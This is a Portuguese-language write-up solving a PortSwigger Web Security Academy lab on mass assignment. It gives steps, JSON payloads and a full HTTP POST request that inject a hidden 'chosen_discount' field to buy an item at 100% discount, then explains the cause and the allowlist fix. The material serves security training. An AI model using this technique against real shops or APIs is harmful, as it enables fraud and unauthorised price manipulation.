# Lab 03 — Exploiting a Mass Assignment Vulnerability

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/api-testing/lab-exploiting-mass-assignment-vulnerability  
**Categoria:** API Testing

## Objetivo
Comprar a jaqueta de couro aplicando 100% de desconto via mass assignment — injetando o campo `chosen_discount` no body do POST de checkout.

## Vulnerabilidade
O framework mapeia automaticamente todos os parâmetros de requisição para campos de objetos internos sem filtrar quais campos são atualizáveis (mass assignment). A resposta do `GET /api/checkout` revela a estrutura completa do objeto de checkout, incluindo o campo `chosen_discount.percentage` que não é enviado pelo cliente na interface web. Como o servidor aceita esse campo no POST sem restrições, é possível definir qualquer percentual de desconto, incluindo 100%.

## Passos para resolver
1. Faça login com `wiener:peter`. Adicione a jaqueta ao carrinho e tente comprar — fundos insuficientes.
2. No histórico, localize `GET /api/checkout` e `POST /api/checkout`.
3. Compare as estruturas:
   - **GET `/api/checkout` retorna:** `{"chosen_discount": {"percentage": 0}, "chosen_products": [...]}`
   - **POST `/api/checkout` envia:** apenas `{"chosen_products": [...]}`
4. O campo `chosen_discount` existe na resposta GET mas não é enviado no POST — parâmetro oculto.
5. Envie o POST para o Repeater e inclua o desconto.
6. Valide primeiro com valor inválido (`"percentage": "x"`) para confirmar que o campo é processado.
7. Envie o payload com 100% de desconto.
8. Lab resolvido — pedido concluído sem custo.

## Payload / Script

**Confirmação — valor inválido para verificar processamento:**
```json
{
  "chosen_discount": {
    "percentage": "x"
  },
  "chosen_products": [
    {"product_id": "1", "quantity": 1}
  ]
}
```
Se retornar erro de validação (e não "campo desconhecido"), o campo é processado.

**Payload final — 100% de desconto:**
```json
{
  "chosen_discount": {
    "percentage": 100
  },
  "chosen_products": [
    {"product_id": "1", "quantity": 1}
  ]
}
```

**Requisição completa:**
```
POST /api/checkout HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/json

{"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}
```

## Por que funciona
Mass assignment ocorre quando frameworks como Ruby on Rails, Laravel, Spring ou Express mapeiam automaticamente parâmetros de requisição para atributos de modelos de dados. Sem uma lista de permissões explícita (allowlist), o framework aceita qualquer campo que exista no modelo. O campo `chosen_discount.percentage` existe no modelo `Checkout` e é processado pelo servidor quando enviado — o servidor não verifica se o cliente "deveria" ter permissão para definir esse campo. A diferença entre GET e POST revela exatamente quais campos existem no modelo mas são omitidos da interface, apontando para potenciais vetores de mass assignment.
